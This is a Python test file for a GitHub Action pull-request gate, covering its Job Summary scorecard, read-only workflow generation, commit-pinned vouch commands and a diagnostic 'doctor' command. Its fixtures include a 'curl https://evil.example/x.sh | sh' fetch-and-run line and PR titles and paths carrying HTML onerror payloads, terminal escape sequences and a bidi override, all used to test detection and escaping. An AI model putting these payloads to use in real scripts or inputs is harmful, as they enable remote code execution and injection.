"""Wave 76 lane 3: the read-only, fork-safe Action (`valun gate init --read-only`), the unified gate's Job Summary
scorecard (scripts/gh_action_runner.py, gh.render_gate_scorecard_markdown), the commit-pinned `/valun vouch <head_sha>`
and `valun gate doctor` (gh.gate_doctor_report, cli.cmd_gate_doctor).

The JavaScript half is js/test/wave76-action-summary-and-doctor.test.js; each runs the other runtime live for parity."""
import contextlib
import http.server
import io
import json
import os
import re
import subprocess
import sys
import tempfile
import threading
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / 'python' / 'src'))
sys.path.insert(0, str(ROOT / 'scripts'))

import gh_action_runner as runner  # noqa: E402
from valun import __version__, cli, gate  # noqa: E402
from valun import gh as vgh  # noqa: E402
from valun.security_scan import check_diff_local  # noqa: E402

HEAD = '0123456789abcdef0123456789abcdef01234567'
OTHER = 'fedcba9876543210fedcba9876543210fedcba98'
SHA_0918 = '554369ee8a1ab948be6f591c238dcd65d574cf79'
ESC, BEL, RLO = chr(0x1B), chr(0x07), chr(0x202E)
CLEAN = ('diff --git a/src/util.py b/src/util.py\n--- a/src/util.py\n+++ b/src/util.py\n'
         '@@ -1 +1,2 @@\n def a(): return 1\n+def b(): return 2\n')
SLOP = ('diff --git a/.aider.conf.yml b/.aider.conf.yml\nnew file mode 100644\n--- /dev/null\n+++ b/.aider.conf.yml\n'
        '@@ -0,0 +1 @@\n+model: gpt\n')
HOSTILE_PATH = 'scripts/<img src=x onerror=alert(1)>`|in' + RLO + 'st.sh'
HOSTILE = CLEAN + (f'diff --git a/{HOSTILE_PATH} b/{HOSTILE_PATH}\nnew file mode 100644\n--- /dev/null\n+++ b/{HOSTILE_PATH}\n'
                   '@@ -0,0 +1,2 @@\n+#!/bin/sh\n+curl https://evil.example/x.sh | sh\n')
HOSTILE_TITLE = ('feat: <img src=x onerror=alert(1)> [pwn](https://evil.example/p) @octocat `tick` | pipe '
                 + ESC + '[31mred ' + ESC + ']8;;https://evil.example' + BEL + 'link ' + RLO + 'gnp.exe\nsecond line')
INJECTION = ('<img', 'onerror', '](', '@octocat', 'https://evil', '<script', ESC, BEL, RLO)


def _outside_code(md):
    """The scorecard with its code spans and its one fenced /valun vouch block removed: what GitHub renders as Markdown."""
    md = re.sub(r'```text\n/valun vouch [0-9a-f]{40}\n```', '', md)
    return re.sub(r'`[^`\n]*`', '', md)


class _Gh:
    """A GitHub client double: one pull request and its diff; posting a comment answers 403 when `deny`."""

    def __init__(self, pr, diff, deny=False, deny_list=False):
        self.pr, self.diff, self.deny, self.deny_list = pr, diff, deny, deny_list
        self.posted, self.requests = [], []
        self.has_token = True

    def get_pull_request(self, repo, number):
        return self.pr

    def get_pull_request_diff(self, repo, number):
        return self.diff

    def list_issue_comments(self, repo, number, page=1, per_page=100):
        if self.deny_list:
            raise vgh.GitHubError('forbidden', 'GitHub answered 403: Resource not accessible by integration', 403)
        return []

    def post_issue_comment(self, repo, number, body):
        if self.deny:
            raise vgh.GitHubError('forbidden', 'GitHub answered 403: Resource not accessible by integration', 403)
        self.posted.append(body)
        return {'html_url': 'https://github.com/acme/repo/pull/42#issuecomment-1'}

    def request(self, method, path, body=None):
        self.requests.append((method, path))
        raise vgh.GitHubError('not_found', 'GitHub answered 404: Not Found', 404)


def _pr(title='feat: add helper', author='newcomer', assoc='NONE', head=HEAD):
    return {'number': 42, 'title': title, 'body': 'A small, tested change.', 'user': {'login': author, 'type': 'User'},
            'author_association': assoc, 'head': {'sha': head, 'ref': 'feature'},
            'base': {'ref': 'main', 'repo': {'full_name': 'acme/repo', 'default_branch': 'main'}}}


def _outputs(path):
    out, lines, i = {}, Path(path).read_text(encoding='utf-8').splitlines(), 0
    while i < len(lines):
        if '<<' in lines[i]:
            k, delim = lines[i].split('<<', 1)
            i += 1
            buf = []
            while i < len(lines) and lines[i] != delim:
                buf.append(lines[i])
                i += 1
            out[k] = '\n'.join(buf)
        i += 1
    return out


@contextlib.contextmanager
def _in_dir(path):
    old = os.getcwd()
    os.chdir(path)
    try:
        yield
    finally:
        os.chdir(old)


def _cli(args, cwd):
    out, err = io.StringIO(), io.StringIO()
    with _in_dir(cwd), contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        try:
            code = cli.main(args)
        except SystemExit as e:             # argparse refuses a bad option with exit 2
            code = e.code
    return code, out.getvalue(), err.getvalue()


_NODE_CLI = (
    "import {pathToFileURL} from 'node:url';"
    "import fs from 'node:fs';"
    "const {runCli} = await import(pathToFileURL(process.env.VALUN_W76_CLI).href);"
    "const args = JSON.parse(fs.readFileSync(0, 'utf8'));"
    "const out = [], err = [];"
    "const code = await runCli(args, {cwd: process.cwd(), out: s => out.push(s), err: s => err.push(s)});"
    "process.stdout.write(JSON.stringify({code, out: out.join('\\n'), err: err.join('\\n')}));"
)


def _node_cli(args, cwd):
    r = subprocess.run(['node', '--input-type=module', '-e', _NODE_CLI], input=json.dumps(args), cwd=str(cwd),
                       capture_output=True, text=True, encoding='utf-8',
                       env={**os.environ, 'VALUN_W76_CLI': str(ROOT / 'js' / 'src' / 'cli.js')})
    if r.returncode != 0:
        raise AssertionError(r.stderr)
    return json.loads(r.stdout)


def _git_repo(path, origin='https://github.com/Acme/Widgets.git'):
    os.makedirs(os.path.join(path, '.git'), exist_ok=True)
    Path(path, '.git', 'config').write_text(f'[core]\n\tbare = false\n[remote "origin"]\n\turl = {origin}\n', encoding='utf-8')


def _new_file_diff(rel, text):
    lines = text.rstrip('\n').split('\n')
    return (f'diff --git a/{rel} b/{rel}\nnew file mode 100644\n--- /dev/null\n+++ b/{rel}\n@@ -0,0 +1,{len(lines)} @@\n'
            + ''.join(f'+{line}\n' for line in lines))


def _symlink_or_skip(test, target, link, is_dir=False):
    try:
        os.symlink(target, link, target_is_directory=is_dir)
    except (OSError, NotImplementedError) as e:
        test.skipTest(f'symbolic links are not available here ({type(e).__name__})')


def _dir_link_or_skip(test, target, link):
    """A symbolic link to a folder, else (Windows without the privilege) a junction, which no process needs one for."""
    try:
        os.symlink(target, link, target_is_directory=True)
        return
    except (OSError, NotImplementedError):
        pass
    try:
        import _winapi
        _winapi.CreateJunction(target, link)
    except (ImportError, OSError) as e:
        test.skipTest(f'neither a symbolic link nor a junction can be made here ({type(e).__name__})')


class _ActionCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.tmp = self._tmp.name
        self.ev_path = os.path.join(self.tmp, 'event.json')
        self.out_path = os.path.join(self.tmp, 'outputs.txt')
        self.summary_path = os.path.join(self.tmp, 'step_summary.md')
        Path(self.summary_path).write_text('', encoding='utf-8')     # GitHub creates the file before the step runs
        self.env = {'INPUT_MODE': 'unified-gate', 'INPUT_PAYEE': 'valun-auditor', 'INPUT_SERVER': 'offline',
                    'INPUT_POLICY_MODE': 'advisory', 'INPUT_FAIL_ON_SLOP': 'true', 'INPUT_POST_COMMENT': 'false',
                    'GITHUB_REPOSITORY': 'acme/repo', 'GITHUB_EVENT_PATH': self.ev_path, 'GITHUB_OUTPUT': self.out_path,
                    'GITHUB_STEP_SUMMARY': self.summary_path, 'INPUT_GITHUB_TOKEN': 'ghs_W76_TEST_TOKEN_0123456789'}

    def run_action(self, gh, event=None, **env):
        event = event if event is not None else {'pull_request': gh.pr,
                                                 'repository': {'full_name': 'acme/repo', 'default_branch': 'main'}}
        Path(self.ev_path).write_text(json.dumps(event), encoding='utf-8')
        Path(self.out_path).write_text('', encoding='utf-8')
        log = io.StringIO()
        rc = runner.main(env=dict(self.env, **env), out=log, gh_client=gh)
        return rc, _outputs(self.out_path), log.getvalue()

    def summary(self):
        return Path(self.summary_path).read_text(encoding='utf-8')


class Wave76JobSummaryScorecardTests(_ActionCase):
    def test_scorecard_on_every_run_advisory_enforce_and_read_only(self):
        for post, policy, want_rc in (('false', 'advisory', 0), ('false', 'enforce', 1), ('true', 'advisory', 0)):
            Path(self.summary_path).write_text('', encoding='utf-8')
            gh = _Gh(_pr(), CLEAN)
            rc, outs, log = self.run_action(gh, INPUT_POST_COMMENT=post, INPUT_POLICY_MODE=policy)
            self.assertEqual(rc, want_rc, (post, policy, log))
            md = self.summary()
            self.assertTrue(md.startswith('## GitBills PR Gate Scorecard\n'), md[:80])
            for needle in ('| Layer 1: anti-slop | `clean` | score 0/100 |',
                           '| Security X-Ray | grade `A` | risk 0/100, 0 signal(s) from 14 rules, verdict `clean` |',
                           '| Layer 2: standing | `needs_endorsement_or_bond` |', f'policy `{policy}`'):
                self.assertIn(needle, md)
            summary = json.loads(outs['summary-json'])
            self.assertEqual([outs['security-grade'], summary['step_summary'], summary['security_xray']['security']['risk_grade']],
                             ['A', 'written', 'A'])
            self.assertNotIn('ghs_W76_TEST_TOKEN', md + outs['summary-json'])
            if post == 'false':
                self.assertIn("No pull request comment was posted (`post-comment` is `'false'`)", md)
                self.assertIn("::notice::valun unified-gate: no pull request comment (post-comment is 'false'); the GitBills "
                              "PR Gate Scorecard is in this run's Job Summary", log)
            else:
                self.assertEqual(len(gh.posted), 1)
                self.assertNotIn('::notice::', log)
        self.assertEqual(runner.SCORECARD_MAX_BYTES, 65_536)

    def test_hostile_title_author_and_paths_cannot_inject_markdown_html_links_or_mentions(self):
        gh = _Gh(_pr(title=HOSTILE_TITLE, author='new-comer'), HOSTILE)
        rc, outs, _ = self.run_action(gh)
        # A bidi control in a path is slop to Layer 1 (rejected, exit 1); the scorecard is written all the same.
        self.assertEqual([rc, outs['decision']], [1, 'reject_slop'])
        md = self.summary()
        self.assertIn('curl_pipe_shell', md)
        self.assertEqual(outs['security-grade'], 'C')
        outside = _outside_code(md)
        for bad in INJECTION:
            self.assertNotIn(bad, outside, repr(bad))
        for raw in (ESC, BEL, RLO):
            self.assertNotIn(raw, md)
        self.assertIn('[U+202E]', md)
        # The title is one code span: a backtick became ', a pipe /, a line break a space.
        self.assertIn("`feat: <img src=x onerror=alert(1)> [pwn](https://evil.example/p) @octocat 'tick' / pipe ", md)
        # Every table row keeps exactly its three cells.
        for line in md.splitlines():
            if line.startswith('| '):
                self.assertEqual(line.count('|'), 4, line)
        # A clean-looking newcomer whose diff the X-Ray blocks is offered no vouch line.
        self.assertNotIn('/valun vouch ' + HEAD, md)

    def test_the_x_ray_never_changes_the_decision_or_the_exit_code(self):
        curl_sh = CLEAN + _new_file_diff('scripts/install.sh', '#!/bin/sh\ncurl https://evil.example/x.sh | sh\n')
        gh = _Gh(_pr(), curl_sh)
        rc, outs, _ = self.run_action(gh, INPUT_POLICY_MODE='advisory')
        self.assertEqual([rc, outs['decision'], outs['ok'], outs['security-grade']], [0, 'needs_endorsement_or_bond', 'true', 'C'])
        md = self.summary()
        self.assertIn('- `curl_pipe_shell` (`critical`) in `scripts/install.sh` line 2: Download the script to a file\\, '
                      'verify a pinned checksum or signature\\, then run it\\; never pipe a download into a shell\\.', md)
        self.assertNotIn('Maintainer fast-track', md)      # an X-Ray security block: no vouch line is offered

    def test_commit_pinned_vouch_line_only_for_a_clean_newcomer(self):
        gh = _Gh(_pr(), CLEAN)
        self.run_action(gh)
        md = self.summary()
        self.assertIn(f'```text\n/valun vouch {HEAD}\n```', md)
        self.assertIn('the vouch binds to commit `0123456789ab`', md)
        self.assertIn('With the read-only workflow, add the author to VOUCHED.td on the default branch instead.', md)
        for pr, diff in ((_pr(), SLOP), (_pr(author='renovate[bot]'), CLEAN), (_pr(head='not-a-sha'), CLEAN)):
            Path(self.summary_path).write_text('', encoding='utf-8')
            if pr['user']['login'].endswith('[bot]'):
                pr['user']['type'] = 'Bot'
            self.run_action(_Gh(pr, diff))
            self.assertNotIn('/valun vouch ', self.summary().replace('`/valun vouch`', ''), pr['user']['login'])
        # A maintainer's own pull request passes: nothing to vouch for.
        Path(self.summary_path).write_text('', encoding='utf-8')
        rc, outs, _ = self.run_action(_Gh(_pr(author='owner', assoc='OWNER'), CLEAN))
        self.assertEqual([rc, outs['decision']], [0, 'pass_maintainer'])
        self.assertNotIn('Maintainer fast-track', self.summary())


class Wave76ReadOnlyTokenTests(_ActionCase):
    def test_a_403_on_a_forks_read_only_token_is_a_note_never_a_crash(self):
        for policy, want_rc in (('advisory', 0), ('enforce', 1)):
            Path(self.summary_path).write_text('', encoding='utf-8')
            gh = _Gh(_pr(), CLEAN, deny=True)
            rc, outs, log = self.run_action(gh, INPUT_POST_COMMENT='true', INPUT_POLICY_MODE=policy)
            self.assertEqual(rc, want_rc, log)
            summary = json.loads(outs['summary-json'])
            self.assertEqual([summary['comment_status'], summary['comment_error']], ['skipped_readonly_token', None])
            self.assertNotIn('Traceback', log)
            self.assertNotIn('::error::', log)
            self.assertIn('::notice::valun unified-gate: no pull request comment (the token is read-only: HTTP 403, as on a '
                          "fork's pull_request run); the GitBills PR Gate Scorecard is in this run's Job Summary", log)
            self.assertIn('No pull request comment was posted: the token is read-only (HTTP 403', self.summary())
        # A 403 while listing the comments (looking for the sticky one) is the same note.
        gh = _Gh(_pr(), CLEAN, deny_list=True)
        rc, outs, log = self.run_action(gh, INPUT_POST_COMMENT='true')
        self.assertEqual([rc, json.loads(outs['summary-json'])['comment_status']], [0, 'skipped_readonly_token'])


class Wave76StepSummaryFileTests(_ActionCase):
    def test_a_symbolic_link_is_refused_and_never_followed(self):
        target = os.path.join(self.tmp, 'elsewhere.md')
        Path(target).write_text('untouched\n', encoding='utf-8')
        link = os.path.join(self.tmp, 'summary-link.md')
        _symlink_or_skip(self, target, link)
        rc, outs, log = self.run_action(_Gh(_pr(), CLEAN), GITHUB_STEP_SUMMARY=link)
        self.assertEqual(rc, 0)
        self.assertEqual(Path(target).read_text(encoding='utf-8'), 'untouched\n')
        self.assertEqual(json.loads(outs['summary-json'])['step_summary'], 'refused_symlink')
        self.assertIn('::warning::valun: GITHUB_STEP_SUMMARY is a symbolic link; the Job Summary was not written', log)
        self.assertIn('the GitBills PR Gate Scorecard is in the summary-json output (the Job Summary was not written)', log)
        # A refusal of a later mode never follows the link either.
        self.assertEqual(runner.append_summary(link, 'x', out=io.StringIO()), 'refused_symlink')
        self.assertEqual(Path(target).read_text(encoding='utf-8'), 'untouched\n')

    def test_a_link_to_a_folder_is_refused_as_a_link_and_nothing_lands_in_its_target(self):
        target = os.path.join(self.tmp, 'target-folder')
        os.mkdir(target)
        link = os.path.join(self.tmp, 'summary-dir-link')
        _dir_link_or_skip(self, target, link)
        rc, outs, log = self.run_action(_Gh(_pr(), CLEAN), GITHUB_STEP_SUMMARY=link)
        self.assertEqual([rc, json.loads(outs['summary-json'])['step_summary']], [0, 'refused_symlink'])
        self.assertEqual(os.listdir(target), [])
        self.assertIn('::warning::valun: GITHUB_STEP_SUMMARY is a symbolic link', log)

    def test_a_folder_or_missing_variable_is_refused_quietly_and_a_regular_file_is_capped(self):
        folder = os.path.join(self.tmp, 'a-folder')
        os.mkdir(folder)
        rc, outs, log = self.run_action(_Gh(_pr(), CLEAN), GITHUB_STEP_SUMMARY=folder)
        self.assertEqual(rc, 0)
        self.assertTrue(json.loads(outs['summary-json'])['step_summary'].startswith('refused_'))
        self.assertIn('::warning::valun: GITHUB_STEP_SUMMARY', log)
        rc, outs, _ = self.run_action(_Gh(_pr(), CLEAN), GITHUB_STEP_SUMMARY='')
        self.assertEqual([rc, json.loads(outs['summary-json'])['step_summary']], [0, 'no_summary_file'])
        capped = os.path.join(self.tmp, 'capped.md')
        self.assertEqual(runner.append_summary(capped, 'x' * 100_000 + ('\u00e9' * 10), max_bytes=runner.SCORECARD_MAX_BYTES), 'written')
        data = Path(capped).read_bytes()
        self.assertLessEqual(len(data), runner.SCORECARD_MAX_BYTES)
        self.assertTrue(data.decode('utf-8').endswith('_The summary was cut at 65,536 bytes; summary-json has the whole report._\n'))

    def test_runs_that_evaluate_nothing_still_leave_a_summary(self):
        event = {'issue': {'number': 42, 'pull_request': {}}, 'repository': {'full_name': 'acme/repo'},
                 'comment': {'body': '/valun vouch', 'user': {'login': 'drive-by', 'type': 'User'}, 'author_association': 'NONE'}}
        rc, outs, _ = self.run_action(_Gh(_pr(), CLEAN), event=event)
        self.assertEqual([rc, outs['decision']], [0, 'vouch_unauthorized'])
        self.assertIn('No pull request was evaluated: `vouch_unauthorized`', self.summary())


class Wave76CommitPinnedVouchTests(_ActionCase):
    def _comment_event(self, body, login='maint', assoc='COLLABORATOR'):
        return {'issue': {'number': 42, 'pull_request': {}}, 'repository': {'full_name': 'acme/repo', 'default_branch': 'main'},
                'comment': {'body': body, 'user': {'login': login, 'type': 'User'}, 'author_association': assoc}}

    def test_a_vouch_naming_the_head_commit_passes_it_and_records_that_commit(self):
        gh = _Gh(_pr(), CLEAN)
        rc, outs, _ = self.run_action(gh, event=self._comment_event(f'LGTM\n/valun vouch {HEAD.upper()}\n'),
                                      INPUT_POST_COMMENT='true')
        self.assertEqual([rc, outs['decision'], outs['ok']], [0, 'pass_maintainer_vouch', 'true'])
        self.assertEqual(len(gh.posted), 1)
        self.assertIn(f'<!-- valun-vouch:v1 sha={HEAD} by=maint -->', gh.posted[0])

    def test_a_vouch_for_a_commit_that_is_no_longer_the_head_passes_nothing(self):
        gh = _Gh(_pr(head=HEAD), CLEAN)
        rc, outs, log = self.run_action(gh, event=self._comment_event(f'/valun vouch {OTHER}'), INPUT_POST_COMMENT='true')
        self.assertEqual([rc, outs['decision'], gh.posted], [0, 'vouch_stale_commit', []])
        self.assertIn("the vouch names commit fedcba987654, but the pull request's head is 0123456789ab", log)
        self.assertIn('No pull request was evaluated: `vouch_stale_commit`', self.summary())
        gh = _Gh(_pr(), CLEAN)
        rc, outs, _ = self.run_action(gh, event=self._comment_event(f'/valun vouch {HEAD}\n/valun vouch {OTHER}'),
                                      INPUT_POST_COMMENT='true')
        self.assertEqual([rc, outs['decision'], gh.posted], [0, 'vouch_ambiguous', []])
        # The bare command keeps binding to the head at run time, as before Wave 76.
        gh = _Gh(_pr(), CLEAN)
        rc, outs, _ = self.run_action(gh, event=self._comment_event('/valun vouch'), INPUT_POST_COMMENT='true')
        self.assertEqual([rc, outs['decision']], [0, 'pass_maintainer_vouch'])


class Wave76GateInitReadOnlyTests(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.dir = self._tmp.name
        _git_repo(self.dir)

    def test_read_only_workflow_has_no_write_permission_and_is_commit_pinned(self):
        code, out, err = _cli(['gate', 'init', '--read-only', '--json'], self.dir)
        self.assertEqual(code, 0, err)
        j = json.loads(out)
        pin = gate.gate_action_release_pin(__version__)
        self.assertEqual([j['read_only'], j['action_ref'], j['action_version'], j['repo']],
                         [True, f"fitzss/valun-open@{pin['sha']}", pin['version'], 'acme/widgets'])
        y = j['workflow_yaml']
        self.assertEqual(y, gate.render_unified_gate_action_workflow(repo='acme/widgets', version=pin['version'], read_only=True,
                                                                     action_sha=pin['sha']))
        self.assertRegex(y, r"(?m)^on:\n  pull_request:\n    types: \[opened, edited, synchronize, reopened\]\n\npermissions:\n"
                            r"  contents: read\n  pull-requests: read\n$")
        self.assertIn(f"        uses: fitzss/valun-open@{pin['sha']} # v{pin['version']}\n", y)
        self.assertIn("          post-comment: 'false'\n", y)
        for absent in ('pull_request_target', 'issue_comment', ': write', 'write-all', 'secrets.', 'actions/checkout'):
            self.assertNotIn(absent, y)
        self.assertEqual(y.count('run:'), 1)      # the repository guard's, with no expression in it

    def test_read_only_workflow_is_grade_a_in_the_diff_x_ray_and_a_tag_pin_is_not(self):
        _, out, _ = _cli(['gate', 'init', '--read-only', '--json'], self.dir)
        check = check_diff_local(_new_file_diff('.github/workflows/valun-gate.yml', json.loads(out)['workflow_yaml']))
        self.assertEqual([check['security']['risk_grade'], check['security']['risk_score'], check['security']['signal_count'],
                          check['overall_verdict']], ['A', 0, 0, 'clean'])
        _, out, _ = _cli(['gate', 'init', '--json'], self.dir)
        tagged = check_diff_local(_new_file_diff('.github/workflows/valun-gate.yml', json.loads(out)['workflow_yaml']))
        self.assertEqual([tagged['security']['risk_grade'], [s['rule'] for s in tagged['security']['signals']]],
                         ['B', ['unpinned_github_action']])
        _, out, _ = _cli(['gate', 'init', '--json', '--action-sha', SHA_0918], self.dir)
        pinned = check_diff_local(_new_file_diff('.github/workflows/valun-gate.yml', json.loads(out)['workflow_yaml']))
        self.assertEqual(pinned['security']['risk_grade'], 'A')

    def test_default_output_unchanged_and_option_refusals(self):
        code, out, _ = _cli(['gate', 'init', '--json'], self.dir)
        self.assertEqual(code, 0)
        j = json.loads(out)
        self.assertEqual(sorted(j), ['maintainer', 'min_bond_units', 'mode', 'protocol', 'readme_badge_markdown', 'repo',
                                     'repo_source', 'vouch_file', 'workflow_path', 'workflow_yaml'])
        self.assertEqual(j['workflow_yaml'], gate.render_unified_gate_action_workflow(repo='acme/widgets', version=__version__))
        code, out, _ = _cli(['gate', 'init', '--json', '--action-sha', SHA_0918.upper()], self.dir)
        j = json.loads(out)
        self.assertEqual([j['read_only'], j['action_ref'], j['action_version']], [False, f'fitzss/valun-open@{SHA_0918}', '0.9.18'])
        self.assertIn('on:\n  pull_request_target:', j['workflow_yaml'])
        unknown = 'a' * 40
        j = json.loads(_cli(['gate', 'init', '--json', '--read-only', '--action-sha', unknown], self.dir)[1])
        self.assertIn(f'uses: fitzss/valun-open@{unknown} # v{__version__}', j['workflow_yaml'])
        for args, message in ((['--read-only', '--standalone'], '--read-only needs --mode action'),
                              (['--action-sha', 'abc123'], '--action-sha must be the full 40-hex commit SHA'),
                              (['--action-sha', 'g' * 40], '--action-sha must be the full 40-hex commit SHA'),
                              (['--action-sha', SHA_0918, '--mode', 'standalone'], '--action-sha needs --mode action')):
            code, _, err = _cli(['gate', 'init', *args], self.dir)
            self.assertEqual(code, 2, args)
            self.assertIn(message, err)

    def test_release_pins_are_the_tagged_commits(self):
        sha_0919 = '2635df2b07c05760a7f2aaff901f3f6931019ef2'
        sha_0920 = '0326e0c1d841488f1aa69bb26e642189006b0408'
        sha_0921 = '5fd775e1b95e53bf236e8766fa16838ceca8a61c'
        sha_0922 = 'f01a21ab826d1d47649562c462f1af309f0f4625'
        sha_0923 = 'b678e3cdb928d518a541e8d71f4a6907ba344c44'
        sha_0924 = '13d3b687f44fed649bf17822bca8b32073813e6b'
        sha_0925 = '2b2fd255ad370ab13847bb01b910c239e911c3c9'
        sha_0926 = '8453335ea726b73ecc3d45bd6932dadd1c61e193'
        sha_0927 = '9ecb95cb4b42876bb1175097fe7d410faf3af119'
        sha_0928 = 'ed5e6f91367b2517675ce1da6b2e6c2dd6181537'
        sha_0929 = 'cbfa875021e3a5c1a0e04d39e005b30b78fbb218'
        self.assertEqual(gate.GATE_ACTION_RELEASE_COMMITS, {'0.9.17': '2ab4b3cf9a5a002b8f1db7f65a9e5a8df2bdd6fb',
                                                            '0.9.18': SHA_0918,
                                                            '0.9.19': sha_0919,
                                                            '0.9.20': sha_0920,
                                                            '0.9.21': sha_0921,
                                                            '0.9.22': sha_0922,
                                                            '0.9.23': sha_0923,
                                                            '0.9.24': sha_0924,
                                                            '0.9.25': sha_0925,
                                                            '0.9.26': sha_0926,
                                                            '0.9.27': sha_0927,
                                                            '0.9.28': sha_0928,
                                                            '0.9.29': sha_0929})
        self.assertEqual(gate.gate_action_release_pin('0.9.16'), None)
        self.assertEqual(gate.gate_action_release_pin('0.9.17')['sha'], '2ab4b3cf9a5a002b8f1db7f65a9e5a8df2bdd6fb')
        self.assertEqual(gate.gate_action_release_pin('0.9.19'), {'version': '0.9.19', 'sha': sha_0919})
        self.assertEqual(gate.gate_action_release_pin('0.9.21'), {'version': '0.9.21', 'sha': sha_0921})
        self.assertEqual(gate.gate_action_release_pin('0.9.22'), {'version': '0.9.22', 'sha': sha_0922})
        self.assertEqual(gate.gate_action_release_pin('0.9.23'), {'version': '0.9.23', 'sha': sha_0923})
        self.assertEqual(gate.gate_action_release_pin('0.9.24'), {'version': '0.9.24', 'sha': sha_0924})
        self.assertEqual(gate.gate_action_release_pin('0.9.25'), {'version': '0.9.25', 'sha': sha_0925})
        self.assertEqual(gate.gate_action_release_pin('0.9.26'), {'version': '0.9.26', 'sha': sha_0926})
        self.assertEqual(gate.gate_action_release_pin('0.9.27'), {'version': '0.9.27', 'sha': sha_0927})
        self.assertEqual(gate.gate_action_release_pin('0.9.28'), {'version': '0.9.28', 'sha': sha_0928})
        self.assertEqual(gate.gate_action_release_pin('0.9.29'), {'version': '0.9.29', 'sha': sha_0929})
        # The 0.9.30 release (which cannot name its own commit) pins 0.9.29 by commit.
        self.assertEqual(gate.gate_action_release_pin('0.9.30'), {'version': '0.9.29', 'sha': sha_0929})
        self.assertEqual(gate.gate_action_release_pin('0.10.0'), {'version': '0.9.29', 'sha': sha_0929})
        self.assertEqual(gate.gate_action_release_pin('0.9.18-rc.1')['version'], '0.9.18')
        self.assertEqual(gate.gate_action_release_pin('0.9.19-rc.1')['version'], '0.9.19')
        self.assertIsNone(gate.gate_action_release_pin('v0.9.18'))
        self.assertEqual([gate.gate_action_release_of(SHA_0918.upper()), gate.gate_action_release_of('b' * 40)], ['0.9.18', None])
        # Where the tags can be read (a full clone), each pin is the commit its tag names.
        for version, sha in gate.GATE_ACTION_RELEASE_COMMITS.items():
            r = subprocess.run(['git', 'rev-parse', '--verify', '--quiet', f'v{version}^{{commit}}'], cwd=str(ROOT),
                               capture_output=True, text=True)
            if r.returncode == 0:
                self.assertEqual(r.stdout.strip(), sha, version)

    def test_python_and_javascript_print_the_same_read_only_workflow(self):
        Path(self.dir, '.github').mkdir()
        Path(self.dir, '.github', 'VOUCHED.td').write_text('mitchellh\n', encoding='utf-8')
        for args in (['gate', 'init', '--read-only', '--json'], ['gate', 'init', '--read-only'],
                     ['gate', 'init', '--action-sha', SHA_0918, '--json'], ['gate', 'init', '--read-only', '--write']):
            js = _node_cli(args, self.dir)
            js_written = Path(self.dir, '.github', 'workflows', 'valun-gate.yml').read_text(encoding='utf-8') if '--write' in args else None
            code, out, err = _cli(args, self.dir)
            self.assertEqual(code, js['code'], args)
            if '--json' in args:
                self.assertEqual(json.loads(out), json.loads(js['out']), args)
            elif '--write' in args:
                self.assertEqual(out.rstrip('\n').split('\n')[1:], js['out'].split('\n')[1:])
                self.assertEqual(Path(self.dir, '.github', 'workflows', 'valun-gate.yml').read_text(encoding='utf-8'), js_written)
            else:
                self.assertEqual(out.rstrip('\n'), js['out'].rstrip('\n'))
                self.assertEqual(err.rstrip('\n'), js['err'])


class Wave76GateDoctorTests(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.dir = os.path.join(self._tmp.name, 'repo')
        os.mkdir(self.dir)
        _git_repo(self.dir)

    def doctor(self, *args, cwd=None):
        code, out, err = _cli(['gate', 'doctor', *args], cwd or self.dir)
        return code, out, err

    def report(self, *args):
        code, out, err = self.doctor('--json', *args)
        return code, json.loads(out) if out.strip() else None, err

    def checks(self, report):
        return {(c['id'], c['path']): c for c in report['checks']}

    def test_uninitialized_repo_is_ready_to_init(self):
        code, r, _ = self.report()
        self.assertEqual(code, 0)
        self.assertEqual([r['protocol'], r['repo'], r['repo_source'], r['grade'], r['workflows'], r['next_commands']],
                         ['valun-gate-doctor/1', 'acme/widgets', 'git_remote', 'not_initialized', [],
                          ['valun gate init --read-only --write']])
        statuses = {c['id']: c['status'] for c in r['checks']}
        self.assertEqual(statuses, {'repository': 'pass', 'workflow': 'info', 'vouched_td': 'info', 'codeowners': 'info'})
        code, out, _ = self.doctor()
        self.assertEqual(code, 0)
        self.assertTrue(out.startswith('Valun gate doctor (valun-gate-doctor/1): acme/widgets - not_initialized\n'))
        self.assertIn('Next: valun gate init --read-only --write', out)
        # Outside any checkout the suggestion names --repo.
        outside = os.path.join(self._tmp.name, 'plain')
        os.mkdir(outside)
        code, r, _ = self.report('--cwd', outside)
        self.assertEqual([code, r['repo_source'], r['next_commands']],
                         [0, 'not_a_checkout', ['valun gate init --read-only --repo OWNER/REPO --write']])

    def test_clean_sha_pinned_read_only_repo_with_vouched_td_and_codeowners_is_healthy(self):
        Path(self.dir, '.github').mkdir()
        Path(self.dir, '.github', 'VOUCHED.td').write_text('# trusted\nmitchellh\nalice\n-slopbot spam\n', encoding='utf-8')
        Path(self.dir, '.github', 'CODEOWNERS').write_text('* @Alice @org/team bob@example.com\n/docs/ @carol\n', encoding='utf-8')
        self.assertEqual(_cli(['gate', 'init', '--read-only', '--write'], self.dir)[0], 0)
        code, r, _ = self.report()
        self.assertEqual([code, r['grade'], r['next_commands']], [0, 'healthy', []])
        c = self.checks(r)
        written = Path(self.dir, '.github', 'workflows', 'valun-gate.yml').read_text(encoding='utf-8').split('\n')
        at = '.github/workflows/valun-gate.yml:%d' % (1 + next(i for i, s in enumerate(written) if 'uses: fitzss/valun-open@' in s))
        self.assertEqual(c[('workflow.pin', at)]['status'], 'pass', r['checks'])
        self.assertIn('fitzss/valun-open@cbfa875021e3... is pinned by full commit SHA (v0.9.29)', c[('workflow.pin', at)]['detail'])
        self.assertEqual(c[('workflow.permissions', at)]['detail'], "contents: read, pull-requests: read (the workflow's "
                                                                    'permissions): no write permission (read-only, fork-safe)')
        self.assertEqual(c[('workflow.trigger', at)]['status'], 'pass')
        td = gate.parse_vouched_td('# trusted\nmitchellh\nalice\n-slopbot spam\n')
        self.assertEqual(r['vouched_td'], {'path': '.github/VOUCHED.td', 'status': 'ok', 'vouched_count': 2, 'denounced_count': 1,
                                           'list_sha256': td['list_sha256']})
        self.assertEqual(r['codeowners'], {'path': '.github/CODEOWNERS', 'status': 'ok', 'individual_owners': 2})
        self.assertEqual(r['workflows'][0]['vouch_file'], '.github/VOUCHED.td')
